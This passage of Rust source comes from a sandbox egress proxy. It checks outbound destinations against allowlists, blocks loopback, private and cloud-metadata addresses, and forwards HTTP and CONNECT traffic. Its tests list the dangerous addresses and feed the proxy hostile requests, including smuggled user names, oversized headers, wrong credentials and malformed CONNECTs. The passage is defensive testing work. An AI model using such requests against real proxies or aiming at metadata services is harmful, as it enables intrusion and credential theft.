                continue;
            }
            if !rule.is_any_public() {
                return Some(Admitted::ByEntry);
            }
            admitted = Some(Admitted::AsPublic);
        }
        admitted
    }

    /// The run, for the log: `unbound` before one binds the listener.
    fn run_label(&self) -> String {
        match self
            .binding
            .read()
            .unwrap_or_else(|e| e.into_inner())
            .as_ref()
        {
            Some(binding) => binding.run_id.to_string(),
            None => "unbound".to_string(),
        }
    }

    fn deny(&self, target: &Target) {
        self.denied_count.fetch_add(1, Ordering::Relaxed);
        let label = target.label();
        let mut denied = lock(&self.denied);
        if denied.len() < MAX_DENIED_REMEMBERED && denied.insert(label.clone()) {
            tracing::info!(run_id = %self.run_label(), destination = %label, "egress denied");
        }
    }
}

// ----- the broker: `run`'s side of a destination ------------------------------------------

/// Why a destination is not given: the status and text its client gets.
#[derive(Debug, Clone, PartialEq, Eq)]
pub struct Refusal {
    pub status: u16,
    pub message: String,
    /// The destination is on none of the run's allowlists: its client gets the header
    /// `x-tinfirm-egress: denied`, which says what to allow. Only that refusal sets it.
    pub off_allowlist: bool,
}

impl Refusal {
    fn new(status: StatusCode, message: impl Into<String>) -> Refusal {
        Refusal {
            status: status.as_u16(),
            message: message.into(),
            off_allowlist: false,
        }
    }

    /// The answer to a destination that is no host and port to connect to: the port 0, no
    /// host, or a host longer than a DNS name. The broker gives it, and so does a front before
    /// it asks `run` (crate::front::serve), whose wire carries no such destination.
    pub(crate) fn bad_destination() -> Refusal {
        Refusal::new(
            StatusCode::BAD_REQUEST,
            "tinfirm egress proxy: CONNECT needs host:port\n",
        )
    }
}

impl RunState {
    /// The broker's decision for `host:port`, which the front half asks for (in this process,
    /// or a front's over its wire): the destination's name or address is checked, then the
    /// allowlists, the tunnel bound and the addresses it resolves to, and only then is a
    /// connection made. A refusal is counted and remembered, as before.
    async fn grant(
        &self,
        host: &str,
        port: u16,
    ) -> std::result::Result<(TcpStream, tokio::sync::OwnedSemaphorePermit), Refusal> {
        if port == 0 || host.is_empty() || host.len() > crate::front::wire::MAX_HOST {
            self.denied_count.fetch_add(1, Ordering::Relaxed);
            return Err(Refusal::bad_destination());
        }
        let target = Target::new(host, port);
        if target.ip.is_none()
            && let Err(why) = check_hostname(&target.host)
        {
            self.denied_count.fetch_add(1, Ordering::Relaxed);
            tracing::info!(run_id = %self.run_label(), why = %why, "egress refused: not a host name");
            return Err(Refusal::new(
                StatusCode::BAD_REQUEST,
                "tinfirm egress proxy: not a host name\n",
            ));
        }
        let Some(admitted) = self.allows(&target) else {
            self.deny(&target);
            return Err(Refusal {
                off_allowlist: true,
                ..Refusal::new(
                    StatusCode::FORBIDDEN,
                    format!(
                        "tinfirm egress proxy: {} is not on this sandbox's allowlist\n",
                        target.label()
                    ),
                )
            });
        };
        let Ok(permit) = self.tunnels.clone().try_acquire_owned() else {
            return Err(Refusal::new(
                StatusCode::SERVICE_UNAVAILABLE,
                "tinfirm egress proxy: too many open tunnels\n",
            ));
        };
        match connect_vetted(self, &target, admitted).await {
            Ok(stream) => {
                self.allowed_count.fetch_add(1, Ordering::Relaxed);
                tracing::debug!(run_id = %self.run_label(), destination = %target.label(), "egress connection");
                Ok((stream, permit))
            }
            Err(refusal) => {
                self.deny(&target);
                Err(refusal)
            }
        }
    }
}

/// Resolves the target and connects to an address that is allowed to be reached: with
/// [`Admitted::AsPublic`], a public one only.
async fn connect_vetted(
    state: &RunState,
    target: &Target,
    admitted: Admitted,
) -> std::result::Result<TcpStream, Refusal> {
    let bad_gateway = |why: String| {
        Refusal::new(
            StatusCode::BAD_GATEWAY,
            format!("tinfirm egress proxy: {why}\n"),
        )
    };
    let addrs: Vec<SocketAddr> = match target.ip {
        Some(ip) => vec![SocketAddr::new(ip, target.port)],
        None => {
            let lookup = tokio::net::lookup_host((target.host.as_str(), target.port));
            match tokio::time::timeout(RESOLVE_TIMEOUT, lookup).await {
                Ok(Ok(addrs)) => addrs.collect(),
                Ok(Err(e)) => {
                    return Err(bad_gateway(format!("cannot resolve {}: {e}", target.host)));
                }
                Err(_) => return Err(bad_gateway(format!("resolving {} timed out", target.host))),
            }
        }
    };
    if addrs.is_empty() {
        return Err(bad_gateway(format!("{} has no address", target.host)));
    }
    let mut refused = None;
    let mut last_error = None;
    for addr in addrs {
        if addr.ip().to_canonical() == state.bind_ip.to_canonical() {
            refused = Some("this host's own");
            continue;
        }
        let why = match admitted {
            Admitted::ByEntry => refused_address(addr.ip(), &state.settings),
            Admitted::AsPublic => refused_public_address(addr.ip()),
        };
        if let Some(why) = why {
            refused = Some(why);
            continue;
        }
        // Any other address of this machine would reach its services (SSH, a Docker API on
        // TCP) as the bridge address does. (The test setting that allows loopback also allows
        // the machine's own addresses, as the test servers run on it; never for a destination
        // that only `--egress-allow-public` admits.)
        if (!state.settings.allow_loopback || admitted == Admitted::AsPublic)
            && is_local_address(addr.ip())
        {
            refused = Some("this host's own");
            continue;
        }
        match tokio::time::timeout(CONNECT_TIMEOUT, TcpStream::connect(addr)).await {
            Ok(Ok(stream)) => {
                let _ = stream.set_nodelay(true);
                return Ok(stream);
            }
            Ok(Err(e)) => last_error = Some(e.to_string()),
            Err(_) => last_error = Some("timed out".to_string()),
        }
    }
    match (last_error, refused) {
        (Some(error), _) => Err(bad_gateway(format!(
            "cannot connect to {}: {error}",
            target.label()
        ))),
        (None, why) => Err(Refusal::new(
            StatusCode::FORBIDDEN,
            format!(
                "tinfirm egress proxy: {} resolves to a {} address, which no allowlist entry opens\n",
                target.label(),
                why.unwrap_or("refused")
            ),
        )),
    }
}

/// A connection given for a destination; `held` (its tunnel's place, or the front's notice
/// that it ended) goes when the connection is done.
pub struct Granted {
    pub stream: TcpStream,
    pub held: Box<dyn Send + Sync>,
}

/// Where the front half gets its connections: the broker in this process, or `run` over a
/// front's wire.
pub trait Connector: Send + Sync + 'static {
    fn connect(
        &self,
        host: String,
        port: u16,
    ) -> std::pin::Pin<
        Box<dyn std::future::Future<Output = std::result::Result<Granted, Refusal>> + Send>,
    >;
}

/// The broker in this process (a host whose sandboxes do not use the bridge).
struct Direct(Arc<RunState>);

impl Connector for Direct {
    fn connect(
        &self,
        host: String,
        port: u16,
    ) -> std::pin::Pin<
        Box<dyn std::future::Future<Output = std::result::Result<Granted, Refusal>> + Send>,
    > {
        let state = self.0.clone();
        Box::pin(async move {
            let (stream, permit) = state.grant(&host, port).await?;
            Ok(Granted {
                stream,
                held: Box::new(permit),
            })
        })
    }
}

// ----- the front half: the proxy's HTTP --------------------------------------------------

/// The proxy's HTTP side for one listener: the credential it wants and where it gets its
/// connections. It parses the client's requests; it decides nothing about destinations.
pub struct FrontHalf {
    expected_auth: String,
    connector: Arc<dyn Connector>,
    shutdown: CancellationToken,
}

impl FrontHalf {
    pub fn new(
        expected_auth: String,
        connector: Arc<dyn Connector>,
        shutdown: CancellationToken,
    ) -> Arc<FrontHalf> {
        Arc::new(FrontHalf {
            expected_auth,
            connector,
            shutdown,
        })
    }
}

/// Serves the proxy's HTTP on the connections of `acceptor` until the half's shutdown.
pub async fn serve(mut acceptor: crate::front::conn::Acceptor, half: Arc<FrontHalf>) {
    let limit = Arc::new(Semaphore::new(MAX_CONNECTIONS));
    loop {
        let permit = tokio::select! {
            _ = half.shutdown.cancelled() => break,
            permit = limit.clone().acquire_owned() => match permit {
                Ok(permit) => permit,
                Err(_) => break,
            },
        };
        let stream = tokio::select! {
            _ = half.shutdown.cancelled() => break,
            accepted = acceptor.accept() => match accepted {
                None => break,
                Some(Ok(stream)) => stream,
                Some(Err(e)) => {
                    tracing::warn!(error = %e, "egress proxy: accept failed");
                    tokio::time::sleep(Duration::from_millis(100)).await;
                    continue;
                }
            },
        };
        let half = half.clone();
        tokio::spawn(async move {
            let _permit = permit;
            let shutdown = half.shutdown.clone();
            let service = hyper::service::service_fn(move |req| {
                let half = half.clone();
                async move { Ok::<_, Infallible>(handle(half, req).await) }
            });
            let mut builder = hyper::server::conn::http1::Builder::new();
            builder
                .timer(TokioTimer::new())
                .header_read_timeout(HEADER_READ_TIMEOUT);
            let connection = builder
                .serve_connection(TokioIo::new(stream), service)
                .with_upgrades();
            tokio::select! {
                result = connection => {
                    if let Err(e) = result {
                        tracing::debug!(error = %e, "egress proxy: connection ended with an error");
                    }
                }
                _ = shutdown.cancelled() => {}
            }
        });
    }
}

fn basic_auth(secret: &str) -> String {
    format!(
        "Basic {}",
        STANDARD.encode(format!("{PROXY_USER}:{secret}"))
    )
}

fn text(status: StatusCode, message: impl Into<String>) -> Response<ProxyBody> {
    let body = Full::new(Bytes::from(message.into()))
        .map_err(|never| match never {})
        .boxed_unsync();
    let mut response = Response::new(body);
    *response.status_mut() = status;
    response.headers_mut().insert(
        header::CONTENT_TYPE,
        HeaderValue::from_static("text/plain; charset=utf-8"),
    );
    response
}

/// The answer to a refused destination; a refusal of the allowlist says so in a header.
fn refused(refusal: Refusal) -> Response<ProxyBody> {
    let status = StatusCode::from_u16(refusal.status).unwrap_or(StatusCode::BAD_GATEWAY);
    let mut response = text(status, refusal.message);
    if refusal.off_allowlist {
        response
            .headers_mut()
            .insert("x-tinfirm-egress", HeaderValue::from_static("denied"));
    }
    response
}

async fn handle(half: Arc<FrontHalf>, req: Request<Incoming>) -> Response<ProxyBody> {
    let authorized = req
        .headers()
        .get(header::PROXY_AUTHORIZATION)
        .is_some_and(|v| secret_eq(v.as_bytes(), half.expected_auth.as_bytes()));
    if !authorized {
        let mut response = text(
            StatusCode::PROXY_AUTHENTICATION_REQUIRED,
            "tinfirm egress proxy: this sandbox's proxy credential is missing or wrong\n",
        );
        response.headers_mut().insert(
            header::PROXY_AUTHENTICATE,
            HeaderValue::from_static("Basic realm=\"tinfirm egress\""),
        );
        return response;
    }
    // A destination names a host and a port, nothing more: no user name in it.
    if req
        .uri()
        .authority()
        .is_some_and(|authority| authority.as_str().contains('@'))
    {
        return text(
            StatusCode::BAD_REQUEST,
            "tinfirm egress proxy: a destination with a user name\n",
        );
    }
    if req.method() == Method::CONNECT {
        return connect(half, req).await;
    }
    forward(half, req).await
}

async fn connect(half: Arc<FrontHalf>, req: Request<Incoming>) -> Response<ProxyBody> {
    let Some(target) = req
        .uri()
        .authority()
        .and_then(|authority| Target::from_authority(authority, None))
    else {
        return text(
            StatusCode::BAD_REQUEST,
            "tinfirm egress proxy: CONNECT needs host:port\n",
        );
    };
    let granted = match half
        .connector
        .connect(target.host.clone(), target.port)
        .await
    {
        Ok(granted) => granted,
        Err(refusal) => return refused(refusal),
    };
    let shutdown = half.shutdown.clone();
    tokio::spawn(async move {
        let Granted { stream, held } = granted;
        let _held = held;
        let upgraded = match hyper::upgrade::on(req).await {
            Ok(upgraded) => upgraded,
            Err(e) => {
                tracing::debug!(error = %e, "egress proxy: the tunnel was not upgraded");
                return;
            }
        };
        let mut client = TokioIo::new(upgraded);
        let mut upstream = stream;
        tokio::select! {
            result = tokio::io::copy_bidirectional(&mut client, &mut upstream) => {
                if let Err(e) = result {
                    tracing::debug!(error = %e, "egress proxy: a tunnel ended with an error");
                }
            }
            _ = shutdown.cancelled() => {}
        }
    });
    Response::new(
        http_body_util::Empty::<Bytes>::new()
            .map_err(|never| match never {})
            .boxed_unsync(),
    )
}

/// Headers that belong to one connection, not to the message: dropped on the way through,
/// with the ones that the `Connection` header names.
pub(crate) fn strip_hop_by_hop(headers: &mut HeaderMap) {
    let named: Vec<HeaderName> = headers
        .get_all(header::CONNECTION)
        .iter()
        .filter_map(|v| v.to_str().ok())
        .flat_map(|v| v.split(','))
        .filter_map(|name| HeaderName::from_bytes(name.trim().as_bytes()).ok())
        .collect();
    for name in named {
        headers.remove(name);
    }
    for name in [
        header::CONNECTION,
        header::PROXY_AUTHENTICATE,
        header::PROXY_AUTHORIZATION,
        header::TE,
        header::TRAILER,
        header::TRANSFER_ENCODING,
        header::UPGRADE,
        HeaderName::from_static("keep-alive"),
        HeaderName::from_static("proxy-connection"),
    ] {
        headers.remove(name);
    }
}

/// A plain `http://` request in absolute form, sent on in origin form.
async fn forward(half: Arc<FrontHalf>, req: Request<Incoming>) -> Response<ProxyBody> {
    let uri = req.uri().clone();
    let (Some("http"), Some(authority)) = (uri.scheme_str(), uri.authority()) else {
        return text(
            StatusCode::BAD_REQUEST,
            "tinfirm egress proxy: this is a proxy; send CONNECT host:port, or a request with an http:// URL\n",
        );
    };
    let Some(target) = Target::from_authority(authority, Some(80)) else {
        return text(StatusCode::BAD_REQUEST, "tinfirm egress proxy: no host\n");
    };
    let (mut parts, body) = req.into_parts();
    let origin_form = uri
        .path_and_query()
        .map_or("/", hyper::http::uri::PathAndQuery::as_str);
    parts.uri = match origin_form.parse() {
        Ok(uri) => uri,
        Err(_) => return text(StatusCode::BAD_REQUEST, "tinfirm egress proxy: bad path\n"),
    };
    let granted = match half
        .connector
        .connect(target.host.clone(), target.port)
        .await
    {
        Ok(granted) => granted,
        Err(refusal) => return refused(refusal),
    };
    strip_hop_by_hop(&mut parts.headers);
    // The destination that was checked is the one the request names, not the one the client's
    // `Host` header claims: another virtual host of the same server must not be reachable.
    if let Ok(host) = HeaderValue::from_str(authority.as_str()) {
        parts.headers.insert(header::HOST, host);
    }
    let bad_gateway = |why: String| {
        text(
            StatusCode::BAD_GATEWAY,
            format!("tinfirm egress proxy: {why}\n"),
        )
    };
    let Granted { stream, held } = granted;
    let (mut sender, connection) =
        match hyper::client::conn::http1::handshake(TokioIo::new(stream)).await {
            Ok(pair) => pair,
            Err(e) => return bad_gateway(format!("{}: {e}", target.label())),
        };
    let shutdown = half.shutdown.clone();
    tokio::spawn(async move {
        // The connection's place is held until the upstream connection ends.
        let _held = held;
        tokio::select! {
            _ = connection => {}
            _ = shutdown.cancelled() => {}
        }
    });
    let outgoing = Request::from_parts(parts, body);
    match tokio::time::timeout(RESPONSE_TIMEOUT, sender.send_request(outgoing)).await {
        Ok(Ok(response)) => {
            let (mut parts, body) = response.into_parts();
            strip_hop_by_hop(&mut parts.headers);
            Response::from_parts(
                parts,
                body.map_err(|e| Box::new(e) as BoxError).boxed_unsync(),
            )
        }
        Ok(Err(e)) => bad_gateway(format!("{}: {e}", target.label())),
        Err(_) => bad_gateway(format!("{} did not answer", target.label())),
    }
}

#[cfg(test)]
mod tests {
    use super::*;
    use std::net::Ipv4Addr;
    use tokio::io::{AsyncReadExt, AsyncWriteExt};

    fn guard_addr(guard: &EgressGuard) -> SocketAddr {
        SocketAddr::new(IpAddr::V4(Ipv4Addr::new(127, 0, 0, 2)), guard.port)
    }

    fn rule(entry: &str) -> Rule {
        Rule::parse(entry).unwrap()
    }

    fn target(host: &str, port: u16) -> Target {
        Target::new(host, port)
    }

    #[test]
    fn rules_parse_and_match() {
        assert!(rule("api.anthropic.com").matches(&target("api.anthropic.com", 443)));
        assert!(rule("API.Anthropic.com.").matches(&target("api.anthropic.com", 443)));
        assert!(!rule("api.anthropic.com").matches(&target("api.anthropic.com", 80)));
        assert!(!rule("api.anthropic.com").matches(&target("evil-api.anthropic.com", 443)));
        assert!(!rule("api.anthropic.com").matches(&target("anthropic.com", 443)));
        assert!(rule("registry.corp:8443").matches(&target("registry.corp", 8443)));
        assert!(rule("registry.corp:*").matches(&target("registry.corp", 1)));
        assert!(rule("mirror.corp:80").matches(&target("mirror.corp", 80)));
        assert!(rule("203.0.113.7").matches(&target("203.0.113.7", 443)));
        assert!(!rule("203.0.113.7").matches(&target("203.0.113.8", 443)));
        assert!(rule("[2001:db8::1]:8443").matches(&target("[2001:db8::1]", 8443)));
        // A name never matches an IP rule, and an IP never matches a name rule.
        assert!(!rule("203.0.113.7").matches(&target("203.0.113.7.example.com", 443)));
        assert!(!rule("example.com").matches(&target("203.0.113.7", 443)));
    }

    #[test]
    fn a_wildcard_means_the_subdomains_only() {
        let wild = rule("*.example.com");
        assert!(wild.matches(&target("a.example.com", 443)));
        assert!(wild.matches(&target("a.b.example.com", 443)));
        assert!(!wild.matches(&target("example.com", 443)));
        assert!(!wild.matches(&target("badexample.com", 443)));
        assert!(!wild.matches(&target(".example.com", 443)));
    }

    #[test]
    fn bad_entries_are_refused() {
        for bad in [
            "",
            "*",
            "*.com",
            "https://example.com",
            "example.com/path",
            "user@example.com",
            "example.com:0",
            "example.com:99999",
            "example.com:https",
            "exa mple.com",
            "-.com..",
            "a..b",
            "[::1",
            "*.*.example.com",
        ] {
            assert!(Rule::parse(bad).is_err(), "{bad:?} must be refused");
        }
    }

    #[test]
    fn rules_print_as_they_parse() {
        for entry in [
            "example.com:443",
            "*.example.com:8443",
            "[2001:db8::1]:443",
            "10.0.0.1:*",
        ] {
            assert_eq!(rule(entry).to_string(), entry);
        }
        assert_eq!(rule("example.com").to_string(), "example.com:443");
    }

    #[test]
    fn urls_become_rules() {
        assert_eq!(
            Rule::for_url("https://nexus.corp/repository/maven-public/").unwrap(),
            rule("nexus.corp:443")
        );
        assert_eq!(
            Rule::for_url("http://10.1.2.3:8081/x").unwrap(),
            rule("10.1.2.3:8081")
        );
        assert!(Rule::for_url("file:///etc/passwd").is_none());
        assert!(Rule::for_url("not a url").is_none());
    }

    #[test]
    fn sandbox_mirrors_are_allowed() {
        let env = |k: &str, v: &str| (k.to_string(), v.to_string());
        let rules = rules_from_sandbox_env(&[
            env("TINFIRM_SANDBOX_MAVEN_MIRROR", "https://nexus.corp/maven/"),
            env("TINFIRM_SANDBOX_NPM_REGISTRY", "https://nexus.corp/npm/"),
            env(
                "TINFIRM_SANDBOX_REGISTRY_MIRRORS",
                "https://a.corp, http://b.corp:5000",
            ),
            env("OTHER", "https://elsewhere.example"),
        ]);
        assert_eq!(
            rules,
            vec![rule("nexus.corp"), rule("a.corp"), rule("b.corp:5000")]
        );
    }

    #[test]
    fn dangerous_addresses_are_refused_whatever_the_rules_say() {
        let strict = EgressSettings::default();
        let private = EgressSettings {
            allow_private: true,
            ..EgressSettings::default()
        };
        let ip = |s: &str| s.parse::<IpAddr>().unwrap();
        for always in [
            "0.0.0.0",
            "127.0.0.1",
            "169.254.169.254",
            "224.0.0.1",
            "255.255.255.255",
            "::",
            "::1",
            "fe80::1",
            "ff02::1",
            "::ffff:127.0.0.1",
            "::ffff:169.254.169.254",
        ] {
            assert!(refused_address(ip(always), &strict).is_some(), "{always}");
            assert!(refused_address(ip(always), &private).is_some(), "{always}");
        }
        for internal in [
            "10.0.0.1",
            "172.16.5.4",
            "172.31.255.255",
            "192.168.1.1",
            "100.64.0.1",
            "100.127.255.255",
            "fd00::1",
            "::ffff:10.0.0.1",
        ] {
            assert!(
                refused_address(ip(internal), &strict).is_some(),
                "{internal}"
            );
            assert!(
                refused_address(ip(internal), &private).is_none(),
                "{internal}"
            );
        }
        for public in [
            "93.184.216.34",
            "172.32.0.1",
            "100.128.0.1",
            "2606:4700::1111",
        ] {
            assert!(refused_address(ip(public), &strict).is_none(), "{public}");
        }
    }

    #[test]
    fn docker_desktop_is_refused_for_the_egress_proxy() {
        let reason = unsupported_sandbox_host("host.docker.internal").unwrap();
        assert!(reason.contains("Docker Engine on Linux"), "{reason}");
        // The gateway of a Linux network, or an address the operator chose, is fine.
        assert!(unsupported_sandbox_host("172.20.0.1").is_none());
        assert!(unsupported_sandbox_host("127.0.0.1").is_none());
    }

    #[test]
    fn options_make_settings() {
        let env = |k: &str, v: &str| (k.to_string(), v.to_string());
        let allow = vec![
            "registry.corp".to_string(),
            "".to_string(),
            "*.example.corp:8443".to_string(),
        ];
        // Without the proxy (--open-network), no option applies.
        assert!(
            EgressSettings::from_options(false, &[], false, false, &[])
                .unwrap()
                .is_none()
        );
        for (allow, private, public) in [
            (allow.as_slice(), false, false),
            (&[][..], true, false),
            (&[][..], false, true),
        ] {
            let err = EgressSettings::from_options(false, allow, private, public, &[]).unwrap_err();
            assert!(
                err.to_string()
                    .contains("need the egress proxy, which --open-network turns off"),
                "{err}"
            );
        }
        let settings = EgressSettings::from_options(
            true,
            &allow,
            true,
            false,
            &[env("TINFIRM_SANDBOX_NPM_REGISTRY", "https://npm.corp/")],
        )
        .unwrap()
        .unwrap();
        assert_eq!(
            settings.allow,
            vec![
                rule("registry.corp"),
                rule("*.example.corp:8443"),
                rule("npm.corp")
            ]
        );
        assert!(settings.allow_private && !settings.allow_loopback);
        // --egress-allow-public adds the one rule that no entry parses to.
        let public = EgressSettings::from_options(true, &[], false, true, &[])
            .unwrap()
            .unwrap();
        assert_eq!(public.allow, vec![Rule::any_public()]);
        assert!(public.allow[0].is_any_public() && !rule("example.com").is_any_public());
        assert_eq!(public.allow[0].to_string(), "<any public address>:*");
        // A bad entry is named, with its reason.
        let err = EgressSettings::from_options(true, &["https://x".into()], false, false, &[])
            .unwrap_err();
        assert!(err.to_string().starts_with("--egress-allow:"), "{err}");
        // The proxy variables belong to the proxy.
        for key in PROXY_ENV {
            let err =
                EgressSettings::from_options(true, &[], false, false, &[env(key, "http://p:1")])
                    .unwrap_err();
            assert!(
                err.to_string().contains(key) && err.to_string().contains("--open-network"),
                "{err}"
            );
        }
        // Without the proxy they stay free (an operator's own proxy).
        assert!(
            EgressSettings::from_options(
                false,
                &[],
                false,
                false,
                &[env("HTTPS_PROXY", "http://p:1")]
            )
            .unwrap()
            .is_none()
        );
    }

    #[test]
    fn the_egress_proxy_is_on_unless_open_network_says_otherwise() {
        // The default, and every way of naming the old opt-in.
        let default = choose_network(false, None, false).unwrap();
        assert!(default.proxy && default.warnings.is_empty() && default.notes.is_empty());
        let named = choose_network(false, Some(true), false).unwrap();
        assert!(named.proxy && named.warnings.is_empty());
        assert_eq!(named.notes, vec![EGRESS_PROXY_NO_EFFECT.to_string()]);
        // --open-network is the way off; an explicit 0 of the old variable is one too, warned.
        let open = choose_network(true, None, false).unwrap();
        assert!(!open.proxy && open.warnings.is_empty());
        let off = choose_network(false, Some(false), false).unwrap();
        assert!(!off.proxy);
        assert_eq!(off.warnings, vec![EGRESS_PROXY_OFF.to_string()]);
        let both_off = choose_network(true, Some(false), false).unwrap();
        assert!(!both_off.proxy);
        // Contradictions and a VM per run are refused, or warned where nothing changes.
        let err = choose_network(true, Some(true), false).unwrap_err();
        assert!(err.to_string().contains("opposite"), "{err}");
        let err = choose_network(true, None, true).unwrap_err();
        assert!(err.to_string().contains("--executor vm"), "{err}");
        let vm = choose_network(false, Some(false), true).unwrap();
        assert!(vm.proxy && vm.warnings[0].contains("always on"));
        assert!(choose_network(false, None, true).unwrap().proxy);
    }

    #[test]
    fn the_public_rule_admits_any_destination_whose_addresses_are_public() {
        let any = Rule::any_public();
        for (host, port) in [
            ("example.com", 443),
            ("example.com", 22),
            ("203.0.113.7", 8080),
            ("2001:db8::1", 1),
        ] {
            assert!(any.matches(&target(host, port)), "{host}:{port}");
        }
        assert!(Rule::parse("*").is_err(), "no entry parses to it");
        let ip = |s: &str| s.parse::<IpAddr>().unwrap();
        // A destination it alone admits reaches a public address only: private ones stay
        // refused, as loopback, link-local and the metadata services do, whatever
        // --egress-allow-private says for the entries.
        for refused in [
            "10.1.2.3",
            "172.16.0.1",
            "192.168.1.1",
            "100.64.0.1",
            "fd12::1",
            "fd00:ec2::254",
            "127.0.0.1",
            "::1",
            "169.254.169.254",
            "168.63.129.16",
            "100.100.100.200",
            "fe80::1",
            "::ffff:10.0.0.1",
        ] {
            assert!(refused_public_address(ip(refused)).is_some(), "{refused}");
        }
        for public in ["1.1.1.1", "8.8.8.8", "2606:4700:4700::1111"] {
            assert!(refused_public_address(ip(public)).is_none(), "{public}");
        }
        // An entry with --egress-allow-private still reaches a private address.
        let private = EgressSettings {
            allow_private: true,
            ..EgressSettings::default()
        };
        assert!(refused_address(ip("10.1.2.3"), &private).is_none());
    }

    #[test]
    fn an_entry_beats_the_public_rule() {
        let state = |allow: Vec<Rule>| RunState {
            binding: RwLock::new(Some(Binding {
                run_id: Uuid::nil(),
                rules: Vec::new(),
            })),
            settings: Arc::new(EgressSettings {
                allow,
                ..EgressSettings::default()
            }),
            bind_ip: "127.0.0.2".parse().unwrap(),
            expected_auth: String::new(),
            tunnels: Arc::new(Semaphore::new(1)),
            denied: Mutex::new(BTreeSet::new()),
            allowed_count: AtomicU64::new(0),
            denied_count: AtomicU64::new(0),
            shutdown: CancellationToken::new(),
        };
        let both = state(vec![Rule::any_public(), rule("registry.corp")]);
        assert_eq!(
            both.allows(&target("registry.corp", 443)),
            Some(Admitted::ByEntry)
        );
        assert_eq!(
            both.allows(&target("example.com", 22)),
            Some(Admitted::AsPublic)
        );
        let entries = state(vec![rule("registry.corp")]);
        assert_eq!(entries.allows(&target("example.com", 443)), None);
    }

    // ----- the proxy, end to end -----------------------------------------------------

    /// A proxy for a test: loopback is reachable, as the allowlist says.
    async fn proxy(allow: &[&str], run_rules: &[&str]) -> (EgressGuard, SocketAddr) {
        let settings = EgressSettings {
            allow: allow.iter().map(|r| rule(r)).collect(),
            allow_private: false,
            allow_loopback: true,
        };
        let endpoint = Endpoint {
            bind: "127.0.0.2:0".parse().unwrap(),
            sandbox_host: "127.0.0.2".into(),
            extra_hosts: Vec::new(),
        };
        let guard = EgressProxy::new(settings, &endpoint)
            .start_run(Uuid::new_v4(), run_rules.iter().map(|r| rule(r)).collect())
            .await
            .unwrap();
        let addr = guard_addr(&guard);
        (guard, addr)
    }

    /// Echoes what it reads, once per connection; returns its address.
    async fn echo_server() -> SocketAddr {
        let listener = TcpListener::bind("127.0.0.1:0").await.unwrap();
        let addr = listener.local_addr().unwrap();
        tokio::spawn(async move {
            while let Ok((mut stream, _)) = listener.accept().await {
                tokio::spawn(async move {
                    let mut buf = [0u8; 1024];
                    while let Ok(n) = stream.read(&mut buf).await {
                        if n == 0 || stream.write_all(&buf[..n]).await.is_err() {
                            break;
                        }
                    }
                });
            }
        });
        addr
    }

    /// Reads a response head: everything up to and including the blank line.
    async fn read_head(stream: &mut TcpStream) -> String {
        let mut head = Vec::new();
        let mut byte = [0u8; 1];
        while !head.ends_with(b"\r\n\r\n") {
            stream.read_exact(&mut byte).await.unwrap();
            head.push(byte[0]);
        }
        String::from_utf8(head).unwrap()
    }

    async fn send_connect(guard: &EgressGuard, authority: &str) -> (TcpStream, String) {
        send_connect_with(guard, authority, Some(guard.proxy_authorization())).await
    }

    async fn send_connect_with(
        guard: &EgressGuard,
        authority: &str,
        auth: Option<&str>,
    ) -> (TcpStream, String) {
        let mut stream = TcpStream::connect(guard_addr(guard)).await.unwrap();
        let auth = auth.map_or(String::new(), |a| format!("Proxy-Authorization: {a}\r\n"));
        stream
            .write_all(
                format!("CONNECT {authority} HTTP/1.1\r\nHost: {authority}\r\n{auth}\r\n")
                    .as_bytes(),
            )
            .await
            .unwrap();
        let head = read_head(&mut stream).await;
        (stream, head)
    }

    /// One plain request (with the run's credential) and the whole answer.
    async fn raw_request(guard: &EgressGuard, request_line_and_headers: &str) -> String {
        let mut stream = TcpStream::connect(guard_addr(guard)).await.unwrap();
        let auth = guard.proxy_authorization();
        stream
            .write_all(
                format!("{request_line_and_headers}Proxy-Authorization: {auth}\r\nConnection: close\r\n\r\n")
                    .as_bytes(),
            )
            .await
            .unwrap();
        let mut answer = String::new();
        stream.read_to_string(&mut answer).await.unwrap();
        answer
    }

    /// A connector that records what the front half asks for and refuses all of it.
    struct Recording(Mutex<Vec<(String, u16)>>);

    impl Connector for Recording {
        fn connect(
            &self,
            host: String,
            port: u16,
        ) -> std::pin::Pin<
            Box<dyn std::future::Future<Output = std::result::Result<Granted, Refusal>> + Send>,
        > {
            lock(&self.0).push((host, port));
            Box::pin(async { Err(Refusal::new(StatusCode::FORBIDDEN, "no\n")) })
        }
    }

    /// Sends `bytes` to `addr` and reads what comes back within a second.
    async fn exchange(addr: SocketAddr, bytes: &[u8]) -> Vec<u8> {
        let mut stream = TcpStream::connect(addr).await.unwrap();
        let _ = stream.write_all(bytes).await;
        let _ = stream.shutdown().await;
        let mut answer = Vec::new();
        let _ = tokio::time::timeout(Duration::from_secs(1), stream.read_to_end(&mut answer)).await;
        answer
    }

    #[tokio::test]
    async fn hostile_clients_of_the_front_half_reach_the_broker_only_with_a_well_formed_request() {
        let listener = TcpListener::bind("127.0.0.1:0").await.unwrap();
        let addr = listener.local_addr().unwrap();
        let recording = Arc::new(Recording(Mutex::new(Vec::new())));
        let auth = basic_auth("the-secret");
        let half = FrontHalf::new(auth.clone(), recording.clone(), CancellationToken::new());
        tokio::spawn(serve(
            crate::front::conn::Acceptor::listener(listener, false),
            half,
        ));
        let a = format!("Proxy-Authorization: {auth}\r\n");
        // Malformed requests, smuggling, oversized heads, wrong credentials: none reaches it.
        let hostile = [
            format!("CONNECT example.com HTTP/1.1\r\n{a}\r\n"),
            format!("CONNECT user@example.com:443 HTTP/1.1\r\n{a}\r\n"),
            format!("GET https://example.com/ HTTP/1.1\r\nHost: example.com\r\n{a}\r\n"),
            format!("GET /relative HTTP/1.1\r\nHost: example.com\r\n{a}\r\n"),
            format!(
                "GET http://example.com/ HTTP/1.1\r\nX: {}\r\n{a}\r\n",
                "y".repeat(512 * 1024)
            ),
            "CONNECT example.com:443 HTTP/1.1\r\nProxy-Authorization: Basic eDp5\r\n\r\n"
                .to_string(),
            "CONNECT example.com:443 HTTP/1.1\r\n\r\n".to_string(),
            format!("CONNECT example.com:443 HTTP/1.1\r\nProxy-Authorization: {auth}x\r\n\r\n"),
            "\x16\x03\x01\x02\x00\x01\x00\x01\x7f\x03\x03".to_string(),
            format!("connect example.com:443 HTTP/1.1\r\n{a}\r\n"),
            format!("GET http://exa mple.com/ HTTP/1.1\r\n{a}\r\n"),
        ];
        for request in &hostile {
            let before = lock(&recording.0).len();
            let answer = exchange(addr, request.as_bytes()).await;
            assert_eq!(lock(&recording.0).len(), before, "{request:.100}");
            let answer = String::from_utf8_lossy(&answer);
            assert!(
                answer.is_empty()
                    || answer.starts_with("HTTP/1.1 4")
